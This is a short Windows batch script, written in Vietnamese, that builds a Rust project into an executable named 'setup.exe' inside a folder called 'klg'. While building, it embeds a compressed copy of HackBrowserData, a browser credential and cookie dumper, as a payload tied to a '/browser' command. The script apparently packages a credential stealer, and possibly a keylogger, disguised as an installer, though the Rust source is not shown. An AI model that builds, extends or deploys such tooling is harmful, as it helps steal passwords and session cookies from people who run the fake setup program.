@echo off
title Dong Goi setup.exe (Rust)
echo ===================================================
echo   BUILD setup.exe TU BAN RUST (cargo)
echo ===================================================
echo.

cd /d "%~dp0"

where cargo >nul 2>nul
if errorlevel 1 (
    echo [ERR] Khong tim thay cargo. Cai Rust tai: https://rustup.rs
    pause
    exit /b
)

if not exist "hbd_payload.xz" (
    if exist "HackBrowserData\hack-browser-data.exe" (
        echo [*] Khong co hbd_payload.xz - build.rs se tu nen HackBrowserData\hack-browser-data.exe bang lzma-rs.
    ) else (
        echo [!] Khong co HackBrowserData\hack-browser-data.exe - lenh /browser se can file cuc bo.
    )
)

echo [*] Dang bien dich ban release ...
cargo build --release
if errorlevel 1 (
    echo.
    echo [ERR] Bien dich that bai! Xem thong tin loi phia tren.
    pause
    exit /b
)

copy /Y "target\release\setup.exe" ".\setup.exe" >nul

echo.
echo ===================================================
echo [OK] Bien dich thanh cong!
echo File dau ra: klg\setup.exe
echo ===================================================
pause
